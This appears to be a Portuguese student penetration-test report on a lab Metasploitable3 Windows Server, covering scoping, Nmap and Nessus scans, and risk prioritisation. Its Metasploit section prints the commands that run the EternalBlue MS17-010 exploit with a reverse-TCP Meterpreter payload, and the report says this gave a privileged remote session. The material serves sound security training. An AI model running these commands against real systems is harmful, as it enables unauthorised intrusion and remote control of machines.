---
tipo: trabalho-academico
titulo_original: Pentest Ofensivo com Metasploit — Exploração e Pós Exploração —  TP1
arquivo_origem: 99 - Anexos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP1.zip
sha256_origem: e2974b1890b0f1b7dd074932590d69d8ea65bed8e57f4c634ae65a8604549ca9
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/governanca-riscos-e-conformidade
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/avaliacoes-e-escopo
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-b871b901ad
titulo_pratica: Escopo e autorização de uma avaliação
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- tema/avaliacoes-e-escopo
competencias:
- Delimitar escopo
- Priorizar ativos
pre_requisitos:
- Inventário de ativos
- Gestão de risco
entrega_esperada: Termo de escopo com serviços incluídos, exclusões e critérios de interrupção.
criterios_avaliacao:
- Registra proprietário e autorização para cada conjunto de ativos.
- Justifica a ordem de revisão pela criticidade operacional.
papel_estudo: trabalho
disciplina: Avaliação com Metasploit
etapa: TP1
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 22 - Governança, riscos e conformidade
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 10
---
# Avaliação com Metasploit · TP1 - Escopo e autorização de uma avaliação

[[00 - Início e mapas/Faculdade/Disciplina - Avaliação com Metasploit|Avaliação com Metasploit]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Avaliação com Metasploit/Mapas/Mapa mental - TP1 - Escopo e autorização de uma avaliação|Mapa mental]]

Pacote original: [[99 - Anexos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP1.zip]]. Arquivos internos: 1. SHA-256: e2974b1890b0f1b7dd074932590d69d8ea65bed8e57f4c634ae65a8604549ca9.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[22 - Governança, riscos e conformidade/Mapa - Governança, riscos e conformidade|Governança, riscos e conformidade]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP1. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP1/main.tex (19453 bytes, SHA-256 ad33c19ba3088911fb59cb81165862998e0ada0452ae18292f57cba75f5aff72)

## main.tex

\titleGM

## Introdução

No contexto atual da segurança da informação, a realização de testes de intrusão (penetration testing) torna-se essencial para a identificação proativa de vulnerabilidades e avaliação da postura de segurança de sistemas computacionais. Este trabalho apresenta a execução controlada de um teste de intrusão em ambiente de laboratório, utilizando uma máquina vulnerável baseada no **Metasploitable3 (Windows Server 2008 R2)**, com o objetivo de simular cenários reais de ataque.

A abordagem adotada seguiu uma metodologia estruturada, iniciando pela definição de escopo e planejamento, passando pelas etapas de reconhecimento, análise e exploração, até a validação e priorização das vulnerabilidades identificadas. Foram utilizadas ferramentas amplamente reconhecidas na área de segurança ofensiva, como **Nmap**, **Nessus** e o **Metasploit Framework**, permitindo não apenas a identificação de falhas, mas também a comprovação prática de sua explorabilidade.

Dentre os principais achados, destaca-se a vulnerabilidade crítica **MS17-010 (EternalBlue)**, que possibilita execução remota de código via protocolo SMB, sendo explorada com sucesso durante os testes. Além disso, outros serviços expostos, como RDP, FTP e HTTP, contribuíram para o aumento da superfície de ataque do sistema.

Este relatório tem como finalidade não apenas documentar os procedimentos realizados, mas também demonstrar, de forma prática, a importância da identificação e mitigação de vulnerabilidades em ambientes computacionais.

## Definição de Escopo e Planejamento do Teste de Intrusão

### Objetivo da Etapa
Esta etapa tem como objetivo estabelecer um planejamento estruturado para o teste de intrusão, garantindo que todas as atividades sejam conduzidas de forma controlada, ética e alinhada ao ambiente de laboratório. A definição adequada do escopo e da metodologia contribui diretamente para a eficiência e segurança das fases posteriores.

### Definição de Escopo

O escopo foi delimitado de forma clara, especificando os ativos autorizados, o modelo de teste e as restrições aplicáveis.

#### Ativos em Escopo

center
tabular|c|c|c|
\hline
**Máquina** & **Endereço IP** & **Descrição** 

\hline
Alvo & 192.168.24.7 & Metasploitable3 (Windows Server 2008 R2) 

\hline
Atacante & Kali Linux & Máquina de testes (Red Team) 

\hline
tabular
center

#### Tipo de Teste

O teste foi conduzido no modelo **caixa-preta**, no qual o avaliador não possui conhecimento prévio detalhado sobre os serviços ativos e vulnerabilidades do sistema alvo, simulando um cenário realista de ataque externo.

#### Fora do Escopo

Foram estabelecidas as seguintes restrições:

    
- Ataques de **negação de serviço (DoS/DDoS)**;
    
- Exploração de sistemas fora da máquina alvo definida;
    
- Engenharia social;
    
- Qualquer ação que comprometa a estabilidade do ambiente virtual.

### Metodologia de Execução

A abordagem metodológica segue um modelo clássico de testes de intrusão, dividido em etapas sequenciais.

#### Etapas do Teste

    
- **Reconhecimento**: Identificação inicial do alvo e coleta de informações;
    
- **Enumeração e Análise**: Identificação de serviços, versões e possíveis vulnerabilidades;
    
- **Exploração**: Tentativa de exploração das vulnerabilidades identificadas;
    
- **Validação**: Confirmação da exploração e análise do impacto obtido.

#### Ferramentas Utilizadas

center
tabular|c|c|c|
\hline
**Ferramenta** & **Fase** & **Finalidade** 

\hline
Nmap & Reconhecimento & Descoberta de portas e serviços 

\hline
Nessus & Análise & Identificação de vulnerabilidades 

\hline
Metasploit Framework & Exploração & Execução de ataques e validação 

\hline
tabular
center

### Descrição do Ambiente de Laboratório

O ambiente consiste em uma infraestrutura virtual controlada, composta por:

    
- Uma máquina atacante baseada em **Kali Linux**;
    
- Uma máquina alvo **Metasploitable3 (Windows Server 2008 R2)**, conhecida por conter vulnerabilidades intencionais para fins educacionais;
    
- Comunicação em rede local, permitindo testes seguros e isolados.

### Coleta Inicial de Informações

#### Varredura com Nmap

Foi realizada uma varredura utilizando o Nmap para identificar portas abertas, serviços ativos e versões.

**Comando utilizado:**
```bash
nmap -sV -sC 192.168.24.7
```
**Resultados obtidos:**

center
tabular|c|c|c|
\hline
**Porta** & **Serviço** & **Versão** 

\hline
21 & FTP & Microsoft ftpd 

\hline
80 & HTTP & Microsoft IIS 7.5 

\hline
135 & RPC & Microsoft Windows RPC 

\hline
445 & SMB & Microsoft Windows Server 2008 R2 

\hline
3389 & RDP & Remote Desktop Protocol 

\hline
tabular
center

A presença de múltiplos serviços expostos indica uma superfície de ataque significativa, especialmente em serviços típicos de ambientes Windows.

#### Análise com Nessus

Foi realizado um scan de vulnerabilidades com o Nessus na máquina alvo.

**Principais vulnerabilidades identificadas:**

    
- **SMB vulnerável** a exploits conhecidos (ex: MS17-010);
    
- Serviço **IIS desatualizado** com falhas conhecidas;
    
- Possíveis falhas de configuração em serviços RPC;
    
- Exposição de serviços administrativos (RDP).

### Síntese do Planejamento

    
- O escopo foi claramente definido e restrito ao ambiente Metasploitable3;
    
- A metodologia adotada segue boas práticas de segurança ofensiva;
    
- Ferramentas adequadas foram selecionadas para cada fase do teste;
    
- Evidências iniciais demonstram a presença de múltiplas superfícies de ataque.

## Utilização Prática do Metasploit Framework

### Objetivo da Etapa
Esta etapa tem como objetivo utilizar o Metasploit Framework como ferramenta central para identificação, exploração e validação de vulnerabilidades no ambiente analisado, com foco na compreensão prática de seus principais componentes.

### Visão Geral do Metasploit

O Metasploit Framework é uma plataforma amplamente utilizada para testes de intrusão, composta por diversos módulos que auxiliam na automação de tarefas ofensivas.

#### Principais Componentes

    
- **msfconsole**: Interface principal para interação com o framework;
    
- **Módulos auxiliares**: Utilizados para varredura e enumeração;
    
- **Módulos de exploit**: Responsáveis por explorar vulnerabilidades;
    
- **Payloads**: Código executado após a exploração bem-sucedida.

### Execução de Módulos

Durante os testes, foram utilizados dois módulos distintos: um módulo auxiliar para identificação da vulnerabilidade e um módulo de exploit para tentativa de comprometimento do sistema.

#### Módulo Auxiliar (Scanner)

**Nome do módulo:**
```bash
auxiliary/scanner/smb/smb_ms17_010
```
**Finalidade:**

Este módulo é utilizado para verificar se o sistema alvo é vulnerável à falha conhecida como **MS17-010 (EternalBlue)**, explorada através do protocolo SMB.

**Configuração utilizada:**

```bash
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.24.7
run
```
**Resultado obtido:**

    
- O scanner identificou que o alvo é **vulnerável ao MS17-010**;
    
- Confirmação da exposição do serviço SMB na porta 445;
    
- Indicação clara de possibilidade de exploração remota.

#### Módulo de Exploit

**Nome do módulo:**
```bash
exploit/windows/smb/ms17_010_eternalblue
```
**Finalidade:**

Explorar a vulnerabilidade MS17-010 para execução remota de código no sistema alvo, utilizando o exploit conhecido como **EternalBlue**.

**Configuração utilizada:**

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.24.7
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.24.X
run
```
**Payload utilizado:**

    
- **windows/x64/meterpreter/reverse\_tcp**

**Resultado obtido:**

    
- Estabelecimento de uma sessão **Meterpreter**;
    
- Acesso remoto ao sistema comprometido;
    
- Execução de comandos no alvo com privilégios elevados.

### Resumo dos Módulos Utilizados

center
tabular|c|c|c|c|
\hline
**Tipo** & **Módulo** & **Serviço** & **Resultado** 

\hline
Scanner & smb\_ms17\_010 & SMB (445) & Vulnerável 

\hline
Exploit & ms17\_010\_eternalblue & SMB (445) & Sucesso 

\hline
tabular
center

### Análise dos Resultados

A utilização do módulo auxiliar permitiu identificar de forma precisa a vulnerabilidade presente no serviço SMB. Em seguida, o uso do módulo de exploit demonstrou que a falha era explorável, resultando no comprometimento completo da máquina alvo.

A vulnerabilidade MS17-010 é considerada crítica devido à sua capacidade de permitir execução remota de código sem autenticação, sendo amplamente explorada em ataques reais.

## Mapeamento Estruturado de Vulnerabilidades

### Objetivo da Etapa
Esta etapa tem como objetivo consolidar e organizar, de forma estruturada, todas as vulnerabilidades identificadas ao longo das fases anteriores, permitindo uma visão clara dos riscos presentes no ambiente analisado.

### Fontes de Dados

Os achados foram obtidos a partir da correlação das seguintes ferramentas:

    
- **Nmap**: Identificação de portas abertas e serviços;
    
- **Nessus**: Detecção automatizada de vulnerabilidades;
    
- **Metasploit**: Validação prática e observações durante exploração.

### Tabela de Vulnerabilidades

center
tabular|c|c|c|c|c|
\hline
**Máquina** & **Porta/Serviço** & **Descrição** & **Severidade** & **Vetor de Ataque** 

\hline
192.168.24.7 & 445 / SMB & Vulnerabilidade MS17-010 (EternalBlue) permitindo execução remota de código & Crítica & Exploit remoto via SMB 

\hline
192.168.24.7 & 80 / HTTP (IIS 7.5) & Servidor web desatualizado com possíveis falhas conhecidas & Alta & Exploração de vulnerabilidades web 

\hline
192.168.24.7 & 3389 / RDP & Exposição de serviço remoto suscetível a brute force & Média & Ataque de força bruta 

\hline
192.168.24.7 & 21 / FTP & Possível configuração insegura ou acesso anônimo & Média & Enumeração e acesso indevido 

\hline
192.168.24.7 & 135 / RPC & Serviço exposto com potencial de enumeração de informações & Baixa & Enumeração remota 

\hline
tabular
center

### Descrição das Vulnerabilidades

#### Vulnerabilidade MS17-010 (EternalBlue)
Trata-se de uma falha crítica no protocolo SMB que permite execução remota de código sem autenticação. Foi identificada via Nessus e confirmada através do módulo scanner e exploit do Metasploit.

#### Servidor IIS Desatualizado
A versão identificada do IIS (7.5) apresenta vulnerabilidades conhecidas que podem ser exploradas para obtenção de informações sensíveis ou execução de código.

#### Serviço RDP Exposto
A exposição do protocolo RDP aumenta a superfície de ataque, podendo permitir tentativas de acesso não autorizado via força bruta ou credenciais comprometidas.

#### Serviço FTP
A presença do serviço FTP pode indicar falhas de configuração, como autenticação fraca ou acesso anônimo habilitado.

#### Serviço RPC
Embora não seja diretamente explorável neste contexto, pode fornecer informações úteis para ataques posteriores.

### Relação com Possíveis Explorações

center
tabular|c|c|c|
\hline
**Vulnerabilidade** & **Possível Exploit** & **Status** 

\hline
MS17-010 & exploit/windows/smb/ms17\_010\_eternalblue & Explorável (confirmado) 

\hline
IIS 7.5 & Módulos HTTP do Metasploit & Não explorado 

\hline
RDP & Ataques de brute force (auxiliary) & Não testado 

\hline
FTP & Enumeração de credenciais & Não testado 

\hline
RPC & Enumeração via scanner & Parcial 

\hline
tabular
center

### Análise Geral

A análise estruturada evidencia que o serviço SMB representa o principal vetor de comprometimento do sistema, devido à presença de uma vulnerabilidade crítica com exploração comprovada. Outros serviços expostos aumentam a superfície de ataque, podendo ser explorados em cenários mais avançados.

## Validação e Priorização de Vulnerabilidades

### Objetivo da Etapa
Esta etapa tem como finalidade validar tecnicamente as vulnerabilidades identificadas por ferramentas automatizadas e estabelecer uma priorização baseada no risco real que cada falha representa para o ambiente.

### Validação das Vulnerabilidades

A validação foi realizada utilizando o Metasploit Framework, permitindo verificar a explorabilidade prática das falhas identificadas.

#### Vulnerabilidade 1: MS17-010 (EternalBlue)

**Serviço afetado:** SMB (porta 445)

**Ferramenta utilizada:** Metasploit

**Procedimento:**

    
- Execução do módulo scanner para confirmação da vulnerabilidade;
    
- Utilização do exploit **ms17\_010\_eternalblue**;
    
- Configuração de payload Meterpreter reverso.

**Resultado:**

    
- Exploração bem-sucedida;
    
- Obtenção de sessão Meterpreter;
    
- Execução remota de comandos no sistema alvo.

**Conclusão:**

A vulnerabilidade foi confirmada como **explorável** e representa um risco crítico ao sistema.

#### Vulnerabilidade 2: Exposição do Serviço RDP

**Serviço afetado:** RDP (porta 3389)

**Ferramenta utilizada:** Metasploit (módulos auxiliares)

**Procedimento:**

    
- Identificação do serviço ativo via Nmap;
    
- Avaliação de possibilidade de brute force utilizando módulos auxiliares;
    
- Análise da superfície de ataque.

**Resultado:**

    
- Serviço confirmado como ativo e acessível;
    
- Não foi realizada exploração completa por restrição de escopo;
    
- Potencial risco identificado em cenários reais.

**Conclusão:**

Embora não explorada diretamente, a exposição do RDP representa um vetor relevante de ataque, especialmente em ambientes com credenciais fracas.

### Critérios de Priorização

A priorização das vulnerabilidades foi realizada com base nos seguintes critérios:

    
- **Impacto**: Consequências da exploração;
    
- **Facilidade de exploração**: Complexidade técnica necessária;
    
- **Exposição**: Acessibilidade do serviço;
    
- **Relevância**: Contexto do ambiente analisado.

### Tabela de Priorização

center
tabular|c|c|c|c|c|
\hline
**Vulnerabilidade** & **Impacto** & **Facilidade** & **Exposição** & **Prioridade** 

\hline
MS17-010 (SMB) & Muito Alto & Alta & Alta & Crítica 

\hline
RDP Exposto & Alto & Média & Alta & Alta 

\hline
IIS Desatualizado & Médio & Média & Alta & Média 

\hline
FTP Possivelmente Inseguro & Médio & Média & Média & Média 

\hline
RPC Exposto & Baixo & Baixa & Média & Baixa 

\hline
tabular
center

### Análise da Priorização

A vulnerabilidade **MS17-010** foi classificada como crítica devido à sua capacidade de permitir execução remota de código sem autenticação, aliada à facilidade de exploração já comprovada na etapa anterior.

A exposição do serviço RDP também apresenta alto risco, principalmente em cenários reais onde credenciais podem ser comprometidas.

As demais vulnerabilidades, embora relevantes, apresentam menor impacto imediato ou exigem maior complexidade para exploração.

## Conclusão 

Com base nas atividades realizadas ao longo do teste de intrusão, observa-se que a adoção de uma metodologia estruturada foi fundamental para a condução eficiente e segura do processo. A definição clara do escopo permitiu delimitar as ações, enquanto a utilização de ferramentas especializadas possibilitou a coleta e análise precisa de informações.A exploração bem-sucedida da vulnerabilidade **MS17-010** evidenciou o alto risco associado a sistemas desatualizados e mal configurados, reforçando a importância da aplicação contínua de patches de segurança e boas práticas de hardening. 

A validação prática das vulnerabilidades demonstrou que falhas identificadas por ferramentas automatizadas podem, de fato, ser exploradas em cenários reais, comprometendo completamente o sistema alvo.Além disso, a priorização dos riscos permitiu identificar quais vulnerabilidades demandam maior atenção, considerando critérios como impacto, facilidade de exploração e exposição. Esse processo é essencial para auxiliar na tomada de decisão em ambientes corporativos.Por fim, conclui-se que o teste de intrusão realizado cumpriu seus objetivos, proporcionando uma visão clara das fragilidades do ambiente analisado e reforçando a relevância da segurança ofensiva como ferramenta estratégica na proteção de sistemas e dados.
